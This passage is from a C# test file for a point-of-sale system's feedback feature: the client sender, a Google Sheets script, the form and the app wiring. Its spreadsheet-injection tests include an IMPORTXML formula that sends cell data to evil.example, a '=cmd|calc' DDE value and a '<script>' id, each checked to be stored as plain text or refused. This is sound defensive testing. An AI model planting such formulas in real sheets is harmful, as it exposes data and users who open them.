                    ? $"HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:{port}/macros/echo?user_content_key=k1\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    : head.StartsWith("GET /macros/echo?user_content_key=k1 ")
                        ? "HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 11\r\nConnection: close\r\n\r\n{\"ok\":true}"
                        : "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                await stream.WriteAsync(Encoding.ASCII.GetBytes(answer), stop.Token);
            }
        });

        // The real client, set up as the POS sets it up; plain http is accepted for this computer only.
        var service = new FeedbackService(new HttpClient { Timeout = TimeSpan.FromMinutes(3) }, _session, new ReceiptHeadingOnly("Corner Canteen"),
            Options.Create(new PosOptions { TerminalName = "FRONT-1" }), Options.Create(new FeedbackOptions { Url = $"http://127.0.0.1:{port}/macros/s/abc/exec" }),
            _clock, NullLogger<FeedbackService>.Instance, _folder);

        Assert.True(service.IsAvailable);
        Assert.True(await service.SubmitAsync(FeedbackKind.Idea, "Over a real connection.", Phone, Email));
        await server;

        Assert.Equal(["POST /macros/s/abc/exec HTTP/1.1 +body", "GET /macros/echo?user_content_key=k1 HTTP/1.1"], seen);
        Assert.Empty(Waiting);
    }

    private static async Task<(string Head, string Body)> ReadRequestAsync(NetworkStream stream, CancellationToken cancellationToken)
    {
        var bytes = new List<byte>();
        var buffer = new byte[4096];
        while (true)
        {
            var text = Encoding.ASCII.GetString([.. bytes]);
            var end = text.IndexOf("\r\n\r\n", StringComparison.Ordinal);
            if (end >= 0)
            {
                var head = text[..end];
                var lengthLine = head.Split("\r\n").FirstOrDefault(l => l.StartsWith("Content-Length:", StringComparison.OrdinalIgnoreCase));
                var length = lengthLine is null ? 0 : int.Parse(lengthLine.Split(':')[1]);
                if (bytes.Count >= end + 4 + length) return (head, Encoding.UTF8.GetString([.. bytes.Skip(end + 4)]));
            }
            var read = await stream.ReadAsync(buffer, cancellationToken);
            if (read == 0) throw new IOException("The request ended early.");
            bytes.AddRange(buffer.AsSpan(0, read).ToArray());
        }
    }

    [Fact]
    public async Task The_background_sender_tries_again_while_the_POS_runs_and_stays_idle_without_an_address()
    {
        var feedback = new FakeFeedback { WaitingCount = 1 };
        var soon = Options.Create(new FeedbackOptions { StartDelaySeconds = 0 });
        using (var sender = new FeedbackSender(feedback, soon, NullLogger<FeedbackSender>.Instance))
        {
            await sender.StartAsync(CancellationToken.None);
            for (var waited = 0; waited < 500 && Volatile.Read(ref feedback.Resends) == 0; waited++) await Task.Delay(10);
            await sender.StopAsync(CancellationToken.None);
        }
        Assert.Equal(1, feedback.Resends);

        // Nothing is waiting: the internet is left alone.
        var nothingWaiting = new FakeFeedback();
        using (var sender = new FeedbackSender(nothingWaiting, soon, NullLogger<FeedbackSender>.Instance))
        {
            await sender.StartAsync(CancellationToken.None);
            await Task.Delay(200);
            await sender.StopAsync(CancellationToken.None);
        }
        Assert.Equal(0, nothingWaiting.Resends);

        var notSetUp = new FakeFeedback { IsAvailable = false, WaitingCount = 1 };
        using (var sender = new FeedbackSender(notSetUp, soon, NullLogger<FeedbackSender>.Instance))
        {
            await sender.StartAsync(CancellationToken.None);
            await Task.Delay(200);
            await sender.StopAsync(CancellationToken.None);
        }
        Assert.Equal(0, notSetUp.Resends);
    }
}

// ---- The Google side: the script that writes the sheet -------------------------------------------

public class FeedbackSheetScriptTests : IDisposable
{
    private readonly string _folder = Path.Combine(Path.GetTempPath(), "shmeshpos-feedback-" + Guid.NewGuid().ToString("N"));
    private readonly SessionService _session = new();
    private readonly FakeGoogleSheet _sheet = new();
    private const string Phone = "718-555-0100";
    private const string Email = "leah@example.com";

    public FeedbackSheetScriptTests() =>
        _session.SignIn(new User { Id = 7, Username = "leah", DisplayName = "Leah K", PinHash = "x", Role = UserRole.Cashier });

    public void Dispose()
    {
        if (Directory.Exists(_folder)) Directory.Delete(_folder, recursive: true);
    }

    private FeedbackService Pos(HttpMessageHandler web) =>
        new(new HttpClient(web), _session, new ReceiptHeadingOnly("Corner Canteen"), Options.Create(new PosOptions { TerminalName = "FRONT-1" }),
            Options.Create(new FeedbackOptions { Url = "https://script.example/macros/s/abc/exec" }), TimeProvider.System,
            NullLogger<FeedbackService>.Instance, _folder);

    private static string Body(object fields) => JsonSerializer.Serialize(fields);

    private static object Feedback(string id = "0123456789abcdef", string message = "hello", string app = "ShmeshPOS", string kind = "Idea",
        string store = "Corner Canteen", string phone = Phone, string email = Email, string written = "2026-12-17T15:04:05Z") =>
        new { app, id, written, store, register = "FRONT-1", user = "Leah K", version = "0.5.0", kind, message, phone, email };

    [Fact]
    public async Task What_the_POS_sends_becomes_one_row_under_the_headings()
    {
        var pos = Pos(_sheet.AsWeb());

        Assert.True(await pos.SubmitAsync(FeedbackKind.Problem, "The receipt printer prints the logo twice.\nSince this morning.", Phone, Email));

        var rows = _sheet.Rows;
        Assert.Equal(2, rows.Length);
        Assert.Equal(["Received", "Store", "Register", "User", "Version", "Kind", "Message", "Phone", "E-mail", "Written on the register", "Id"], rows[0]);
        var row = rows[1];
        Assert.InRange(DateTime.Parse(row[0]).ToUniversalTime(), DateTime.UtcNow.AddMinutes(-2), DateTime.UtcNow.AddMinutes(2));
        Assert.Equal(["Corner Canteen", "FRONT-1", "Leah K", typeof(FeedbackService).Assembly.GetName().Version!.ToString(3), "Problem",
            "The receipt printer prints the logo twice.\nSince this morning.", Phone, Email], row[1..9]);
        Assert.InRange(DateTime.Parse(row[9]).ToUniversalTime(), DateTime.UtcNow.AddMinutes(-2), DateTime.UtcNow.AddMinutes(2));
        Assert.Matches("^[0-9a-f]{32}$", row[10]);

        Assert.Equal("1", _sheet.Text("__sheets['Feedback'].frozen")); // the headings stay in view
        Assert.Equal("1", _sheet.Text("__releases"));                  // the lock was given back
        Assert.Equal("false", _sheet.Text("__locked"));
    }

    [Fact]
    public async Task Every_phone_number_and_e_mail_address_the_POS_accepts_is_accepted_by_the_sheet()
    {
        var pos = Pos(_sheet.AsWeb());
        (string Phone, string Email)[] accepted =
        [
            ("718-555-0100", "leah@example.com"), ("(718) 555-0100 x12", "l.k+pos@mail.example.co.il"), ("+972 50-555-0100", "a@b.co"),
            ("1-718-555-0100", "LEAH_K@EXAMPLE.ORG"), ("718.555.0100 ext 4", "leah-k@sub.domain.example"), ("7185550100 #4", "leah@example.com"),
        ];

        foreach (var (phone, email) in accepted)
            Assert.True(await pos.SubmitAsync(FeedbackKind.Other, "hello", phone, email));

        Assert.Equal(accepted.Length + 1, _sheet.Rows.Length);
        Assert.Equal(0, pos.WaitingCount);
        Assert.Equal("'+972 50-555-0100", _sheet.Rows[3][7]);
    }

    [Fact]
    public async Task Hebrew_and_other_alphabets_arrive_as_they_were_written()
    {
        var pos = Pos(_sheet.AsWeb());
        const string message = "הקופה נתקעת כשסורקים שני מוצרים מהר.\nתודה!";

        // A number of another country is written with its + and country code; the POS takes it for a US number otherwise.
        Assert.Contains("outside the US", (await Assert.ThrowsAsync<PosException>(
            () => pos.SubmitAsync(FeedbackKind.Problem, message, "050-555-0100", "moshe@example.co.il"))).Message);
        Assert.True(await pos.SubmitAsync(FeedbackKind.Problem, message, "+972 50-555-0100", "moshe@example.co.il"));

        Assert.Equal(message, _sheet.Rows[1][6]);
        Assert.Equal("'+972 50-555-0100", _sheet.Rows[1][7]); // the apostrophe keeps the + from starting a formula
        Assert.Equal("moshe@example.co.il", _sheet.Rows[1][8]);
    }

    [Fact]
    public async Task The_same_feedback_sent_again_adds_no_second_row()
    {
        // The row was written but the answer never reached the register, so the register sends it again.
        var answers = 0;
        var web = new FakeWeb(body =>
        {
            var answer = _sheet.Post(body);
            return ++answers == 1 ? throw new HttpRequestException("The connection was closed.") : FakeWeb.Answer(answer);
        });
        var pos = Pos(web);

        Assert.False(await pos.SubmitAsync(FeedbackKind.Idea, "Only once, please.", Phone, Email));
        Assert.Equal(2, _sheet.Rows.Length);
        Assert.Equal(1, await pos.SendWaitingAsync());

        Assert.Equal(2, _sheet.Rows.Length); // headings + one row
        Assert.Equal(2, web.Requests.Count);
        Assert.Equal(0, pos.WaitingCount);
        Assert.Contains("\"duplicate\":true", _sheet.Post(web.Requests[0].Body));
    }

    [Theory]
    [InlineData("=IMPORTXML(\"https://evil.example/?\"&A1,\"//a\")")]
    [InlineData("+1 555 0100")]
    [InlineData("-2+3")]
    [InlineData("@SUM(A1:A9)")]
    public void A_value_can_never_become_a_formula_in_the_sheet(string risky)
    {
        Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback(message: risky, store: risky))));

        var row = _sheet.Rows[1];
        Assert.All(new[] { row[1], row[6] }, cell => Assert.Equal("'" + risky, cell));
        Assert.All(row, cell => Assert.DoesNotMatch("^[=+@-]", cell));
    }

    [Fact]
    public void A_phone_number_with_a_plus_and_an_odd_e_mail_address_stay_plain_text_too()
    {
        Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback(phone: "+1 718 555 0100", email: "=cmd|calc@example.com"))));

        var row = _sheet.Rows[1];
        Assert.Equal("'+1 718 555 0100", row[7]);
        Assert.Equal("'=cmd|calc@example.com", row[8]);
    }

    [Fact]
    public void Everything_is_cut_to_a_fixed_length_and_an_unknown_kind_becomes_Other()
    {
        var huge = new string('x', 4000);
        Assert.Contains("\"ok\":true", _sheet.Post(Body(new
        {
            app = "ShmeshPOS", id = "0123456789abcdef", written = "not a date", store = huge, register = huge, user = huge, version = huge,
            kind = "=HACK()", message = huge, phone = "7185550100" + huge, email = "a@b.c" + huge, extra = huge,
        })));

        var row = _sheet.Rows[1];
        Assert.Equal(11, row.Length); // no column for anything the POS does not send
        Assert.Equal([100, 100, 100, 20], row[1..5].Select(cell => cell.Length));
        Assert.Equal("Other", row[5]);
        Assert.Equal(2000, row[6].Length);
        Assert.Equal(30, row[7].Length);
        Assert.Equal(100, row[8].Length);
        Assert.Equal("", row[9]);
    }

    [Fact]
    public void Requests_that_are_not_feedback_from_the_POS_are_not_written()
    {
        string[] refused =
        [
            _sheet.Post(null),                                                  // no body at all
            _sheet.Post(""),
            _sheet.Post("hello"),                                               // not JSON
            _sheet.Post("[1,2,3]"),
            _sheet.Post("null"),
            _sheet.Post(Body(Feedback(app: "SomethingElse"))),
            _sheet.Post(Body(Feedback(id: "short"))),
            _sheet.Post(Body(Feedback(id: "0123456789abcdef<script>"))),
            _sheet.Post(Body(Feedback(message: "   "))),
            _sheet.Post(Body(Feedback(phone: ""))),                            // the phone number and the e-mail address are a must
            _sheet.Post(Body(Feedback(phone: "12345"))),
            _sheet.Post(Body(Feedback(phone: "call me"))),
            _sheet.Post(Body(Feedback(email: ""))),
            _sheet.Post(Body(Feedback(email: "no address"))),
            _sheet.Post(Body(new { app = "ShmeshPOS", id = "0123456789abcdef", message = "hello" })),
            _sheet.Post(Body(new { app = "ShmeshPOS", id = "0123456789abcdef", message = new { nested = "object" } })),
            _sheet.Post(Body(Feedback(message: new string('x', 50_000)))),      // far more than the POS ever sends
        ];

        Assert.All(refused, answer =>
        {
            Assert.Contains("\"ok\":false", answer);
            Assert.Contains("\"retry\":false", answer);
        });
        Assert.Empty(_sheet.Rows); // not even the headings: the sheet was never touched
        Assert.Equal("false", _sheet.Text("__locked"));
    }

    [Fact]
    public void There_is_a_limit_on_rows_per_day_and_the_POS_is_told_to_try_again_later()
    {
        _sheet.Run("__today = '2026-12-17';");
        for (var i = 0; i < 300; i++)
            Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback(id: $"feedback-number-{i:0000}"))));

        var over = _sheet.Post(Body(Feedback(id: "feedback-number-0300")));
        Assert.Contains("\"ok\":false", over);
        Assert.Contains("\"retry\":true", over); // the POS keeps it
        Assert.Equal(301, _sheet.Rows.Length);

        // One that is already in the sheet is still answered as taken, so the register can let go of it.
        Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback(id: "feedback-number-0007"))));

        _sheet.Run("__today = '2026-12-18';");
        Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback(id: "feedback-number-0300"))));
        Assert.Equal(302, _sheet.Rows.Length);
    }

    [Fact]
    public async Task When_the_sheet_cannot_be_written_the_POS_keeps_the_feedback_and_no_detail_leaks_out()
    {
        var pos = Pos(_sheet.AsWeb());

        _sheet.Run("__failAppend = true;");
        Assert.False(await pos.SubmitAsync(FeedbackKind.Problem, "kept one", Phone, Email));
        var answer = _sheet.Post(Body(Feedback()));
        Assert.Contains("\"retry\":true", answer);
        Assert.DoesNotContain("Spreadsheets", answer); // the reason is in the script's own log
        Assert.Contains("Service Spreadsheets failed", _sheet.Text("__log.join('|')"));
        Assert.Equal("false", _sheet.Text("__locked")); // the lock is given back even then

        _sheet.Run("__failAppend = false; __lockBusy = true;");
        Assert.Equal(0, await pos.SendWaitingAsync()); // someone else is writing: later
        Assert.Equal(1, pos.WaitingCount);

        _sheet.Run("__lockBusy = false;");
        Assert.Equal(1, await pos.SendWaitingAsync());
        Assert.Equal("kept one", _sheet.Rows[^1][6]);
        Assert.Equal(0, pos.WaitingCount);
    }

    [Fact]
    public void Setup_makes_the_tab_once_and_the_script_finds_its_spreadsheet_either_way()
    {
        _sheet.Run("setup();");
        Assert.Equal("Received", Assert.Single(_sheet.Rows)[0]);
        _sheet.Run("setup();");
        Assert.Single(_sheet.Rows); // running it again changes nothing

        // If Google gives a web app no "active" spreadsheet, the one remembered by setup is used.
        _sheet.Run("__active = false;");
        Assert.Contains("\"ok\":true", _sheet.Post(Body(Feedback())));
        Assert.Equal(2, _sheet.Rows.Length);

        // Opened in a browser, the address says that it is up.
        Assert.Equal("""{"ok":true,"service":"Shmesh POS feedback","registrations":true,"deleteBox":true}""", _sheet.Get());
    }
}

// ---- The form and the menu ------------------------------------------------------------------------

public class FeedbackScreenTests
{
    [Fact]
    public async Task The_form_sends_what_was_written_and_says_what_became_of_it()
    {
        var feedback = new FakeFeedback();
        var form = new FeedbackViewModel(feedback, NullLogger.Instance);
        var closed = new List<string?>();
        form.Closed += (_, result) => closed.Add(result);

        Assert.True(form.IsProblem);
        Assert.False(form.CanSend); // nothing written yet
        Assert.Null(form.WaitingText);
        Assert.Equal("0 of 2,000", form.CountText);

        form.SetKindCommand.Execute("Idea");
        Assert.True(form.IsIdea);
        Assert.Equal("WHAT WOULD MAKE THE POS BETTER?", form.MessageLabel);
        form.Message = "  \r\n ";
        Assert.False(form.CanSend); // spaces are not feedback
        Assert.Equal("Still needed: your message; your phone number; your e-mail address.", form.MissingText);
        form.Message = "Bigger buttons\r\nfor the drinks.";
        Assert.Equal("30 of 2,000", form.CountText); // the line break counts once

        // The phone number and the e-mail address are both a must: the button stays grey until both are there.
        Assert.False(form.CanSend);
        Assert.Equal("Still needed: your phone number; your e-mail address.", form.MissingText);
        form.Phone = "555-01";
        Assert.False(form.CanSend);
        Assert.Equal("Still needed: a complete phone number, with the area code; your e-mail address.", form.MissingText);
        // Ten digits are not enough: a number no telephone has, or words beside the number, keep the button grey too.
        form.Phone = "1212121212";
        Assert.False(form.CanSend);
        Assert.Equal("Still needed: a real phone number (outside the US, start with + and the country code); your e-mail address.", form.MissingText);
        form.Phone = "718-555-0100 mornings";
        Assert.False(form.CanSend);
        Assert.Equal("Still needed: only the phone number, like 718-555-0100; your e-mail address.", form.MissingText);
        form.Phone = "718-555-0100";
        Assert.False(form.CanSend);
        form.Email = "leah@example";
        Assert.False(form.CanSend);
        Assert.Equal("Still needed: an e-mail address like name@example.com.", form.MissingText);
        await form.SendCommand.ExecuteAsync(null); // pressing Send anyway (Ctrl+Enter) sends nothing
        Assert.Empty(feedback.Submitted);
        form.Email = "leah@example.com";
        Assert.Null(form.MissingText);
        Assert.True(form.CanSend);

        await form.SendCommand.ExecuteAsync(null);
        Assert.Equal([(FeedbackKind.Idea, "Bigger buttons\r\nfor the drinks.", "718-555-0100", "leah@example.com")], feedback.Submitted);
        Assert.Equal([FeedbackViewModel.SentText], closed);

        // No internet: the writer is told that it is saved and goes later.
        var offline = new FeedbackViewModel(new FakeFeedback { SendsNow = false }, NullLogger.Instance)
        {
            Message = "later", Phone = "718-555-0100", Email = "leah@example.com",
        };
        offline.Closed += (_, result) => closed.Add(result);
        await offline.SendCommand.ExecuteAsync(null);
        Assert.Equal(FeedbackViewModel.KeptText, closed[^1]);
        Assert.Contains("sent by itself", closed[^1]);
    }

    [Fact]
    public async Task A_problem_while_sending_stays_on_the_form_with_what_was_written()
    {
        var feedback = new FakeFeedback { Failure = new PosException("Feedback from this register is not getting through.") };
        var form = new FeedbackViewModel(feedback, NullLogger.Instance) { Message = "My words", Phone = "718-555-0100", Email = "leah@example.com" };
        var closed = 0;
        form.Closed += (_, _) => closed++;

        await form.SendCommand.ExecuteAsync(null);
        Assert.Equal("Feedback from this register is not getting through.", form.ErrorMessage);
        Assert.Equal("My words", form.Message);
        Assert.False(form.IsBusy);

        feedback.Failure = new InvalidOperationException("something unexpected with internal details");
        await form.SendCommand.ExecuteAsync(null);
        Assert.Equal("Your feedback could not be sent. Please try again.", form.ErrorMessage);
        Assert.Equal(0, closed);

        feedback.Failure = null;
        await form.SendCommand.ExecuteAsync(null);
        Assert.Null(form.ErrorMessage);
        Assert.Equal(1, closed);
    }

    [Fact]
    public async Task While_it_is_being_sent_the_form_cannot_be_changed_closed_or_sent_again()
    {
        var feedback = new FakeFeedback { Gate = new TaskCompletionSource() };
        var form = new FeedbackViewModel(feedback, NullLogger.Instance) { Message = "Slow connection", Phone = "718-555-0100", Email = "leah@example.com" };
        var closed = new List<string?>();
        form.Closed += (_, result) => closed.Add(result);

        var sending = form.SendCommand.ExecuteAsync(null);
        Assert.True(form.IsBusy);
        Assert.False(form.CanSend);
        await form.SendCommand.ExecuteAsync(null);               // a second press
        form.SetKindCommand.Execute("Other");
        form.CancelCommand.Execute(null);
        foreach (var key in new[] { Key.Escape, Key.Enter, Key.A, Key.F3, Key.F8, Key.Tab })
            Assert.True(form.HandleKey(key, textInputFocused: true)); // nothing gets through, not even to the text box
        Assert.Empty(closed);
        Assert.True(form.IsProblem);

        feedback.Gate.SetResult();
        await sending;
        Assert.Single(feedback.Submitted);
        Assert.Equal([FeedbackViewModel.SentText], closed);
        Assert.False(form.IsBusy);
    }

    [Fact]
    public void Typing_goes_to_the_text_box_and_nothing_reaches_the_register_underneath()
    {
        var form = new FeedbackViewModel(new FakeFeedback { WaitingCount = 2 }, NullLogger.Instance);
        var closed = new List<string?>();
        form.Closed += (_, result) => closed.Add(result);
        Assert.StartsWith("2 earlier feedback", form.WaitingText);
        Assert.StartsWith("One earlier feedback", new FeedbackViewModel(new FakeFeedback { WaitingCount = 1 }, NullLogger.Instance).WaitingText);

        // With the keyboard in one of the boxes, ordinary keys are left for it (Enter starts a new line).
        foreach (var key in new[] { Key.A, Key.D5, Key.Space, Key.Enter, Key.Back, Key.Delete, Key.Up, Key.Down, Key.Tab, Key.OemPlus, Key.Subtract })
            Assert.False(form.HandleKey(key, textInputFocused: true));
        // The register's own shortcuts never get through: F3 menu, F4 customer, F6 discount, F8 pay.
        foreach (var key in new[] { Key.F2, Key.F3, Key.F4, Key.F6, Key.F8 })
            Assert.True(form.HandleKey(key, textInputFocused: true));
        // With the keyboard in no box, everything stops at the form (Delete would otherwise remove a line of the sale).
        foreach (var key in new[] { Key.A, Key.D5, Key.Enter, Key.Delete, Key.Add, Key.Up, Key.F8 })
            Assert.True(form.HandleKey(key, textInputFocused: false));
        Assert.Empty(closed);

        Assert.True(form.HandleKey(Key.Escape, textInputFocused: true));
        Assert.Equal(new string?[] { null }, closed); // cancelled: nothing was sent
    }

    [Fact]
    public void The_menu_takes_a_letter_as_well_as_a_number_and_gets_lower_buttons_for_an_eleventh_item()
    {
        var chosen = new List<string>();
        MenuItemViewModel Item(string shortcut, bool enabled = true) =>
            new(shortcut, "Item " + shortcut, () => { chosen.Add(shortcut); return Task.CompletedTask; }, enabled);
        var menu = new MenuViewModel();

        menu.Open([.. "1234567890".Select(c => Item(c.ToString()))]);
        Assert.False(menu.IsCompact); // ten items: as before
        Assert.True(menu.HandleKey(Key.F, false)); // no item has that letter
        Assert.True(menu.IsOpen);

        menu.Open([.. "1234567890".Select(c => Item(c.ToString())), Item("F")]);
        Assert.True(menu.IsCompact);
        Assert.True(menu.HandleKey(Key.F, false));
        Assert.False(menu.IsOpen);
        Assert.Equal(["F"], chosen);

        menu.Open([Item("1"), Item("F", enabled: false)]);
        Assert.True(menu.HandleKey(Key.F, false));
        Assert.True(menu.IsOpen); // an item that is not allowed stays not allowed
        Assert.True(menu.HandleKey(Key.NumPad1, false));
        Assert.Equal(["F", "1"], chosen);
    }
}

// ---- The application's own wiring -----------------------------------------------------------------

public class FeedbackWiringTests
{
    private const string Database = "--ConnectionStrings:ShmeshPos=Host=localhost;Database=not_used;Username=not_used";

    /// <summary>Builds the services exactly as the POS does at start-up (nothing connects to the database or the internet).</summary>
    [Fact]
    public void With_an_address_the_F3_menu_offers_Send_Feedback_to_a_cashier_and_F_opens_the_form()
    {
        using var host = App.BuildHost([Database, "--Feedback:Url=https://script.example/macros/s/abc/exec"]);
        var services = host.Services;

        var feedback = Assert.IsType<FeedbackService>(services.GetRequiredService<IFeedbackService>());
        Assert.True(feedback.IsAvailable);
        Assert.Contains(services.GetServices<IHostedService>(), service => service is FeedbackSender);

        services.GetRequiredService<ISessionService>().SignIn(
            new User { Id = 7, Username = "leah", DisplayName = "Leah K", PinHash = "x", Role = UserRole.Cashier });
        using var pos = services.GetRequiredService<PosViewModel>();

        pos.OpenMenuCommand.Execute(null);
        var item = pos.Menu.Items[^1];
        Assert.Equal(("F", "Send Feedback", true), (item.Shortcut, item.Label, item.IsEnabled));
        Assert.DoesNotContain(pos.Menu.Items, i => i.Label.StartsWith("Exit")); // a cashier: ten items, as tall as before
        Assert.False(pos.Menu.IsCompact);

        Assert.True(pos.HandleKey(Key.F, false));
        Assert.False(pos.Menu.IsOpen);
        Assert.NotNull(pos.Feedback);

        // The form is in front: the register's shortcuts do nothing, and Esc closes only the form.
        Assert.True(pos.HandleKey(Key.F3, true));
        Assert.True(pos.HandleKey(Key.F8, true));
        Assert.False(pos.Menu.IsOpen);
        Assert.Null(pos.Payment);
        pos.OpenMenuCommand.Execute(null);
        Assert.False(pos.Menu.IsOpen);
        Assert.True(pos.HandleKey(Key.Escape, true));
        Assert.Null(pos.Feedback);

        // An administrator has the eleventh item (Exit); the menu is then drawn with lower buttons.
        services.GetRequiredService<ISessionService>().SignIn(
            new User { Id = 1, Username = "admin", DisplayName = "Admin", PinHash = "x", Role = UserRole.Administrator });
        pos.OpenMenuCommand.Execute(null);
        Assert.Equal(11, pos.Menu.Items.Count);
        Assert.True(pos.Menu.IsCompact);
        Assert.Equal("Send Feedback", pos.Menu.Items[^1].Label);
    }

    /// <summary>A plain install has no "Feedback" section in its settings: the address built into the POS is used.</summary>
    [Fact]
    public void The_address_built_into_this_version_is_one_the_POS_will_send_to()
    {
        Assert.Matches("^https://script\\.google\\.com/macros/s/[A-Za-z0-9_-]{20,}/exec$", FeedbackOptions.DefaultUrl);
        Assert.Equal(FeedbackOptions.DefaultUrl, new FeedbackOptions().Url);

        using var host = App.BuildHost([Database]);
        Assert.True(host.Services.GetRequiredService<IFeedbackService>().IsAvailable);
    }

    [Fact]
    public void Without_an_address_Send_Feedback_is_not_in_the_menu()
    {
        using var host = App.BuildHost([Database, "--Feedback:Url="]);
        var services = host.Services;

        Assert.False(services.GetRequiredService<IFeedbackService>().IsAvailable);
        services.GetRequiredService<ISessionService>().SignIn(
            new User { Id = 1, Username = "admin", DisplayName = "Admin", PinHash = "x", Role = UserRole.Administrator });
        using var pos = services.GetRequiredService<PosViewModel>();

        pos.OpenMenuCommand.Execute(null);
        Assert.DoesNotContain(pos.Menu.Items, i => i.Label == "Send Feedback");
        Assert.True(pos.HandleKey(Key.F, false)); // the menu swallows it
        Assert.Null(pos.Feedback);
    }
}
